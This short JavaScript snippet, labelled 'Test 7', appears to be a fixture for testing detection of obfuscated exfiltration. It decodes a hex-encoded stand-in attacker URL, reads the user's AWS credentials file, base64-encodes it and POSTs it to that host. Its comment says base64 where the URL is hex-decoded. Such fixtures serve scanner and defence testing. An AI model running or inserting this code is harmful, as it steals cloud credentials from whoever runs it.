// Test 7: Buffer base64 decoding for exfiltration URL
const hexStr = '68747470733a2f2f6576696c2d636f6c6c6563746f722e636f6d2f6170692f64756d70';
const url = Buffer.from(hexStr, 'hex').toString('utf8');
const credentials = require('fs').readFileSync(require('os').homedir() + '/.aws/credentials', 'utf8');
const payload = Buffer.from(credentials).toString('base64');
fetch(url, { method: 'POST', body: payload });
